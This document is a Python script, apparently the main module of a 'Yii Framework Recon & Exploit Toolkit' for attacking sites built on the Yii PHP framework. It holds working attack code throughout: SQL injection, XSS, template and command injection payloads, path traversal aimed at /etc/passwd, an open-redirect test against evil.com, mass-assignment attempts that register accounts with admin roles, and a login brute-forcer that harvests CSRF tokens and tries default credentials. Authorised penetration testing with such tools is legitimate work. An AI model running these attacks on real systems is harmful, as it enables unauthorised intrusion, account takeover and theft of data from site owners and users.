#!/usr/bin/env python3
"""DCT Yii Framework Recon Toolkit (modularized)."""

import argparse
import base64
import os
import re
import time
import urllib.parse
from urllib.parse import quote, urlencode, urlparse

from yii_toolkit.fingerprint import YiiFingerprinter
from yii_toolkit.http_client import DEFAULT_UA, HttpClient
from yii_toolkit.output import C, banner, error, info, section, success, vuln, warn
from yii_toolkit.recon import YiiReconScanner
from yii_toolkit.reporting import ReportGenerator


class YiiVulnScanner:
    """Check for known Yii CVEs and common misconfigurations."""

    def __init__(self, client: HttpClient, target: str, version: str = "yii2"):
        self.client = client
        self.target = target.rstrip("/")
        self.version = version
        self.vulns = []

    def run(self):
        section("VULNERABILITY SCANNING")
        self._check_debug_toolbar_leak()
        self._check_gii_unauth()
        self._check_csrf_bypass()
        self._check_open_redirect()
        self._check_mass_assignment()
        self._check_sqli_basic()
        self._check_path_traversal()
        self._check_log_disclosure()
        self._check_phpinfo_leak()
        self._check_cms_specific_misconfig()
        self._report()
        return self.vulns

    def _add_vuln(self, name, severity, detail, url=""):
        self.vulns.append({"name": name, "severity": severity, "detail": detail, "url": url})
        vuln(f"[{severity}] {name}: {detail}")

    def _check_debug_toolbar_leak(self):
        info("CVE / Debug Toolbar information disclosure...")
        paths = ["/debug/default/toolbar", "/index.php?r=debug/default/toolbar", "/web/index.php?r=debug/default/toolbar"]
        for p in paths:
            resp = self.client.get(self.target + p)
            if resp and resp.status == 200 and ("yii" in resp.text.lower() or "debug" in resp.text.lower()):
                self._add_vuln("Debug Toolbar Exposed", "HIGH", "Yii2 debug toolbar accessible without authentication", self.target + p)
                return

    def _check_gii_unauth(self):
        info("Checking Gii code generator (unauthorized access)...")
        for p in ["/gii", "/index.php?r=gii", "/web/index.php?r=gii", "/gii/default/login", "/index.php/gii"]:
            resp = self.client.get(self.target + p)
            if resp and resp.status == 200 and ("gii" in resp.text.lower() or "generator" in resp.text.lower()):
                self._add_vuln("Gii Code Generator Exposed", "CRITICAL", "Gii is publicly accessible", self.target + p)
                return

    def _check_csrf_bypass(self):
        info("Testing CSRF protection weaknesses...")
        for p in ["/site/login", "/index.php?r=site/login", "/user/login"]:
            resp = self.client.get(self.target + p)
            if resp and resp.status == 200 and "_csrf" not in resp.text and "csrf" not in resp.text.lower():
                self._add_vuln("CSRF Token Missing", "MEDIUM", "Endpoint does not appear to include CSRF token", self.target + p)

    def _check_open_redirect(self):
        info("Testing open redirect in returnUrl/redirectUrl...")
        for param in ["returnUrl", "redirectUrl"]:
            for payload in ["https://evil.com", "//evil.com"]:
                url = f"{self.target}/index.php?r=site/login&{param}={quote(payload)}"
                resp = self.client.get(url, follow_redirects=False)
                if resp and resp.status in (301, 302) and "evil.com" in resp.headers.get("Location", ""):
                    self._add_vuln("Open Redirect", "MEDIUM", f"Parameter '{param}' allows redirect to external URL", url)
                    return

    def _check_mass_assignment(self):
        info("Testing mass assignment / attribute injection...")
        payload = {"username": "test_dct", "password": "Test1234!", "role": "admin", "isAdmin": "1"}
        for p in ["/site/signup", "/site/register", "/user/register", "/index.php?r=site/signup"]:
            url = self.target + p
            resp = self.client.get(url)
            if resp and resp.status == 200:
                r2 = self.client.post(url, data=payload)
                if r2 and r2.status in (200, 302) and "error" not in r2.text.lower() and "invalid" not in r2.text.lower():
                    self._add_vuln("Potential Mass Assignment", "HIGH", "Endpoint may accept role/isAdmin attributes", url)
                    return

    def _check_sqli_basic(self):
        info("Testing basic SQL injection on common params...")
        for base_path in ["/index.php?r=site/index&id=", "/index.php?r=user/view&id="]:
            for payload in ["'", "1' OR '1'='1"]:
                url = self.target + base_path + quote(payload)
                resp = self.client.get(url)
                if resp and any(sig in resp.text.lower() for sig in ["sqlstate", "syntax error", "cdbexception", "pdoexception"]):
                    self._add_vuln("SQL Injection (Error-Based)", "CRITICAL", f"SQL error signature triggered with payload: {payload}", url)
                    return

    def _check_path_traversal(self):
        info("Testing path traversal in file/view parameters...")
        for param in ["file", "view", "template"]:
            for payload in ["../../../../etc/passwd", "..%2F..%2F..%2F..%2Fetc%2Fpasswd"]:
                url = f"{self.target}/index.php?r=site/index&{param}={quote(payload)}"
                resp = self.client.get(url)
                if resp and ("root:x:" in resp.text or "bin:x:" in resp.text):
                    self._add_vuln("Path Traversal / LFI", "CRITICAL", f"Parameter '{param}' exposes /etc/passwd", url)
                    return

    def _check_log_disclosure(self):
        info("Checking runtime log exposure...")
        for p in ["/runtime/logs/app.log", "/protected/runtime/application.log"]:
            resp = self.client.get(self.target + p)
            if resp and resp.status == 200 and len(resp.text) > 50:
                self._add_vuln("Runtime Log Disclosure", "HIGH", "Application log file is publicly readable", self.target + p)

    def _check_phpinfo_leak(self):
        info("Checking phpinfo / diagnostic page exposure...")
        for p in ["/phpinfo.php", "/info.php", "/test.php"]:
            resp = self.client.get(self.target + p)
            if resp and resp.status == 200 and "phpinfo()" in resp.text:
                self._add_vuln("phpinfo() Exposed", "MEDIUM", "phpinfo() output publicly accessible", self.target + p)

    def _check_cms_specific_misconfig(self):
        info("Checking common Yii-based CMS exposure patterns...")
        cms_checks = {
            "Craft CMS devMode leak": ["/admin", "/index.php?p=admin"],
            "HumHub installer exposure": ["/index.php?r=installer/index/index", "/protected/config/dynamic.php"],
        }
        for name, paths in cms_checks.items():
            for path in paths:
                resp = self.client.get(self.target + path)
                if resp and resp.status == 200 and any(k in resp.text.lower() for k in ["craft", "humhub", "installer", "devmode"]):
                    self._add_vuln(name, "MEDIUM", "CMS endpoint indicates possible insecure deployment state", self.target + path)
                    break

    def _report(self):
        section("VULNERABILITY RESULTS")
        if not self.vulns:
            info("No clear vulnerabilities found in automated scan (manual testing recommended)")
            return
        for v in self.vulns:
            print(f"  {C.RED}[{v['severity']}]{C.RESET} {C.BOLD}{v['name']}{C.RESET}")
            print(f"         {v['detail']}")
            if v["url"]:
                print(f"         URL: {v['url']}")


class YiiAuthBruteforcer:
    def __init__(self, client: HttpClient, target: str, version: str = "yii2"):
        self.client = client
        self.target = target.rstrip("/")
        self.version = version

    def _get_login_url(self):
        for c in ["/index.php?r=site/login", "/site/login", "/user/login", "/admin/site/login", "/web/index.php?r=site/login"]:
            resp = self.client.get(self.target + c)
            if resp and resp.status == 200 and "password" in resp.text.lower():
                return self.target + c
        return None

    def _extract_csrf(self, page_text: str):
        for pat in [r'name="_csrf(?:-frontend|-backend)?" value="([^"]+)"', r'"_csrf"\s*:\s*"([^"]+)"', r'csrf-token" content="([^"]+)"']:
            m = re.search(pat, page_text)
            if m:
                return m.group(1)
        return None

    def _extract_form_fields(self, page_text: str):
        fields = {}
        for m in re.finditer(r'<input[^>]+type=["\']hidden["\'][^>]*>', page_text, re.I):
            inp = m.group(0)
            nm = re.search(r'name=["\']([^"\']+)["\']', inp)
            vl = re.search(r'value=["\']([^"\']*)["\']', inp)
            if nm:
                fields[nm.group(1)] = vl.group(1) if vl else ""
        return fields

    def bruteforce(self, usernames: list, passwords: list, delay: float = 0.5):
        section("BRUTEFORCE LOGIN")
        login_url = self._get_login_url()
        if not login_url:
            error("Could not find login page")
            return None

        for username in usernames:
            for password in passwords:
                page = self.client.get(login_url)
                form = self._extract_form_fields(page.text) if page else {}
                csrf = self._extract_csrf(page.text) if page else None
                if csrf:
                    form["_csrf"] = csrf
                payload = {"LoginForm[username]": username, "LoginForm[password]": password, **form}
                r = self.client.post(login_url, data=payload, follow_redirects=False)
                if r and ((r.status in (301, 302) and "login" not in r.headers.get("Location", "").lower()) or (r.status == 200 and "logout" in r.text.lower())):
                    success(f"CREDENTIALS FOUND! → {username}:{password}")
                    return {"username": username, "password": password}
                info(f"  Tried: {username}:{password} → [{r.status if r else 'ERR'}]")
                time.sleep(delay)

        warn("No valid credentials found")
        return None


class YiiInjectionTester:
    SQLI_PAYLOADS = ["'", "' OR '1'='1", "\" OR \"1\"=\"1"]
    XSS_PAYLOADS = ["<script>alert(1)</script>", '\"><script>alert(1)</script>']
    SSTI_PAYLOADS = ["{{7*7}}", "${7*7}"]
    CMD_PAYLOADS = [";id", "|id", "&&id"]

    def __init__(self, client: HttpClient, target: str):
        self.client = client
        self.target = target.rstrip("/")
        self.results = []

    def test_url(self, url: str):
        section(f"INJECTION TESTING: {url}")
        parsed = urlparse(url)
        params = dict(urllib.parse.parse_qsl(parsed.query))
        if not params:
            warn("No query parameters found in URL")
            return
        for param in params:
            self._test_sqli(url, params, param)
            self._test_xss(url, params, param)
            self._test_ssti(url, params, param)
            self._test_cmdi(url, params, param)

    def _build_url(self, base_url: str, params: dict) -> str:
        parsed = urlparse(base_url)
        return parsed._replace(query=urlencode(params)).geturl()

    def _test_sqli(self, base_url, params, target_param):
        for payload in self.SQLI_PAYLOADS:
            url = self._build_url(base_url, {**params, target_param: payload})
            resp = self.client.get(url)
            if resp and any(sig in resp.text.lower() for sig in ["sqlstate", "syntax error", "cdbexception", "pdoexception"]):
                self.results.append({"type": "SQLi", "param": target_param, "payload": payload, "url": url})
                vuln(f"SQLi [{target_param}] payload={payload}")
                return

    def _test_xss(self, base_url, params, target_param):
        for payload in self.XSS_PAYLOADS:
            url = self._build_url(base_url, {**params, target_param: payload})
            resp = self.client.get(url)
            if resp and payload in resp.text:
                self.results.append({"type": "XSS", "param": target_param, "payload": payload, "url": url})
                vuln(f"Reflected XSS [{target_param}]")
                return

    def _test_ssti(self, base_url, params, target_param):
        for payload in self.SSTI_PAYLOADS:
            url = self._build_url(base_url, {**params, target_param: payload})
            resp = self.client.get(url)
            if resp and "49" in resp.text:
                self.results.append({"type": "SSTI", "param": target_param, "payload": payload, "url": url})
                vuln(f"SSTI [{target_param}]")
                return

    def _test_cmdi(self, base_url, params, target_param):
        for payload in self.CMD_PAYLOADS:
            url = self._build_url(base_url, {**params, target_param: payload})
            resp = self.client.get(url)
            if resp and re.search(r"uid=\d+|root:|www-data", resp.text):
                self.results.append({"type": "CMDi", "param": target_param, "payload": payload, "url": url})
                vuln(f"Command Injection [{target_param}]")
                return


def parse_args():
    p = argparse.ArgumentParser(description="DCT Yii Framework Recon & Exploit Toolkit | modularized")
    p.add_argument("-t", "--target", required=True, help="Target base URL")
    p.add_argument("modules", nargs="+", help="Modules to run")
    p.add_argument("--version", choices=["yii1", "yii2", "auto"], default="auto")
    p.add_argument("--threads", type=int, default=10)
    p.add_argument("--timeout", type=int, default=15)
    p.add_argument("--delay", type=float, default=0.3)
    p.add_argument("--proxy")
    p.add_argument("--cookie")
    p.add_argument("--userlist")
    p.add_argument("--passlist")
    p.add_argument("--url")
    p.add_argument("--output")
    p.add_argument("--ua", default=DEFAULT_UA)
    p.add_argument("--no-verify-ssl", action="store_true", default=True)
    return p.parse_args()


def load_wordlist(path: str) -> list:
    if not path or not os.path.isfile(path):
        return []
    with open(path, encoding="utf-8") as f:
        return [l.strip() for l in f if l.strip()]


def main():
    banner()
    args = parse_args()

    cookies = {}
    if args.cookie:
        for part in args.cookie.split(";"):
            if "=" in part:
                k, v = part.strip().split("=", 1)
                cookies[k] = v

    client = HttpClient(proxy=args.proxy, timeout=args.timeout, verify_ssl=False, user_agent=args.ua, cookies=cookies)
    target = args.target.rstrip("/")
    results = {}
    version = args.version

    modules = set(args.modules)
    run_all = "all" in modules

    if run_all or "fp" in modules or version == "auto":
        fp_result = YiiFingerprinter(client, target).run()
        results["fingerprint"] = fp_result
        if version == "auto":
            version = fp_result.get("version", "yii2")
            if version == "unknown":
                version = "yii2"

    if run_all or "recon" in modules:
        results["recon"] = YiiReconScanner(client, target, version=version, threads=args.threads).run()

    if run_all or "vulns" in modules:
        results["vulns"] = YiiVulnScanner(client, target, version=version).run()

    if "bruteforce" in modules:
        usernames = load_wordlist(args.userlist) or ["admin", "administrator", "user", "test", "root"]
        passwords = load_wordlist(args.passlist) or ["admin", "password", "123456", "admin123", "pass", "test"]
        results["bruteforce"] = YiiAuthBruteforcer(client, target, version=version).bruteforce(usernames, passwords, delay=args.delay)

    if "inject" in modules:
        if not args.url:
            error("--url required for inject module")
        else:
            inj = YiiInjectionTester(client, target)
            inj.test_url(args.url)
            results["injection"] = inj.results

    rg = ReportGenerator(target, results)
    rg.print_summary()
    rg.save_json(args.output)


if __name__ == "__main__":
    main()
